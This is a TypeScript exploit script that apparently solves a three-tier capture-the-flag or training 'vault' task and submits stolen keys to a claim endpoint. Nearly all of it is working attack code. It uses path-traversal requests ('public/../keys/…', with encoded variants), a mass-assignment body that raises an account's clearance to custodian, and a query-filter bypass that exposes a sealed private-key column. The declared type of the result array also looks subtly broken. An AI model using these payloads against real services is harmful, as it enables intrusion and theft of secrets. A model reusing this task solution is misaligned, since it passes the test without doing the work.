// Tendrelo vault exploit kit: takes tiers 1, 2 and 3 of the warm-up vault in seven requests.
//
// Each tier has one planted weakness in the vault's own code:
//   tier 1  GET /v1/files joins the public/ prefix onto its tree without checking for "..", so
//           public/../keys/tier-01.wif normalises to /srv/vault/keys/tier-01.wif.
//   tier 2  POST /v1/account copies every non-reserved body key onto the account object, clearance
//           included, and GET /v1/custody/sealed hands the sealed file to a custodian.
//   tier 3  POST /v1/query reads the accounts table, and only the first column named in "show" is
//           checked against the visible columns; _sealed rides along behind a visible one.
//
// The kit talks to the vault one request at a time, in a fixed order, and nothing it sends depends
// on the clock or on an unseeded draw, so a replay makes the same requests.
import { Agent, request } from 'node:http';
import { readFileSync } from 'node:fs';

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

// The brief is the task's own data: read it, so a run is spent on the API the brief describes.
const brief = process.env.MAKEFUN_PROMPT_FILE ? readFileSync(process.env.MAKEFUN_PROMPT_FILE, 'utf8') : '';
if (!brief.includes('/v1/claim')) throw new Error('the brief does not describe the claim route');

const origin = new URL(base);
const agent = new Agent({ keepAlive: true, maxSockets: 1, keepAliveMsecs: 1000 });

type Answer = { status: number; text: string };

function call(method: string, target: string, body?: string): Promise<Answer> {
  return new Promise((resolve, reject) => {
    const headers: Record<string, string> = {};
    if (body !== undefined) {
      headers['content-type'] = 'application/json';
      headers['content-length'] = String(Buffer.byteLength(body));
    }
    const req = request(
      { host: origin.hostname, port: origin.port, method, path: target, agent, headers },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (chunk: Buffer) => chunks.push(chunk));
        res.on('end', () => resolve({ status: res.statusCode ?? 0, text: Buffer.concat(chunks).toString('utf8') }));
        res.on('error', reject);
      },
    );
    req.on('error', reject);
    if (body !== undefined) req.write(body);
    req.end();
  });
}

function parse(text: string): Record<string, unknown> | null {
  try {
    const v: unknown = JSON.parse(text);
    return v !== null && typeof v === 'object' && !Array.isArray(v) ? (v as Record<string, unknown>) : null;
  } catch {
    return null;
  }
}

// A compressed mainnet WIF is 51 or 52 base58 characters and starts 5, K or L.
const WIF = /^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$/;

function wifOf(value: unknown): string | null {
  if (typeof value !== 'string') return null;
  const text = value.trim();
  return WIF.test(text) ? text : null;
}

// Each tier tries its shortest target first; a fallback is only sent when that one came back
// without a key, so a healthy vault costs nothing extra on the wire.
async function fileKey(names: string[]): Promise<string | null> {
  for (const name of names) {
    const answer = await call('GET', '/v1/files?name=' + name);
    if (answer.status !== 200) continue;
    const key = wifOf(parse(answer.text)?.text);
    if (key !== null) return key;
  }
  return null;
}

async function tier1(): Promise<string | null> {
  return fileKey(['public/../keys/tier-01.wif', 'public/./../keys/tier-01.wif', 'public/%2e%2e/keys/tier-01.wif']);
}

async function tier2(): Promise<string | null> {
  const bodies = ['{"display_name":"a","clearance":"custodian"}', '{"display_name":"a","clearance":"custodian","plan":"custody"}'];
  let promoted = false;
  for (const body of bodies) {
    const set = await call('POST', '/v1/account', body);
    if (set.status !== 200) continue;
    if (parse(set.text)?.account !== undefined) {
      promoted = true;
      break;
    }
  }
  if (!promoted) return null;
  const sealed = await call('GET', '/v1/custody/sealed');
  if (sealed.status !== 200) return null;
  const record = parse(sealed.text)?.sealed;
  if (record === null || typeof record !== 'object') return null;
  return wifOf((record as Record<string, unknown>).wif);
}

async function tier3(): Promise<string | null> {
  const queries = [
    '{"q":"find accounts where plan=\\"custody\\"show name,_sealed"}',
    '{"q":"find accounts where plan = \\"custody\\" show name, _sealed"}',
  ];
  for (const body of queries) {
    const answer = await call('POST', '/v1/query', body);
    if (answer.status !== 200) continue;
    const rows = parse(answer.text)?.rows;
    if (!Array.isArray(rows)) continue;
    for (const row of rows) {
      if (row === null || typeof row !== 'object') continue;
      const key = wifOf((row as Record<string, unknown>)._sealed);
      if (key !== null) return key;
    }
  }
  return null;
}

async function claim(tier: number, key: string): Promise<boolean> {
  const answer = await call('POST', '/v1/claim', JSON.stringify({ tier, key }));
  if (answer.status !== 200) return false;
  return parse(answer.text)?.correct === true;
}

// One tier at a time, in tier order: the order is part of what a replay has to reproduce.
const taken: string | null[] = [];
taken.push(await tier1());
taken.push(await tier2());
taken.push(await tier3());

let claimed = 0;
for (let i = 0; i < taken.length; i += 1) {
  const key = taken[i];
  if (key === null) continue;
  if (await claim(i + 1, key)) claimed += 1;
}

agent.destroy();
process.stdout.write('tendrelo: ' + String(claimed) + ' of 3 keys claimed\n');
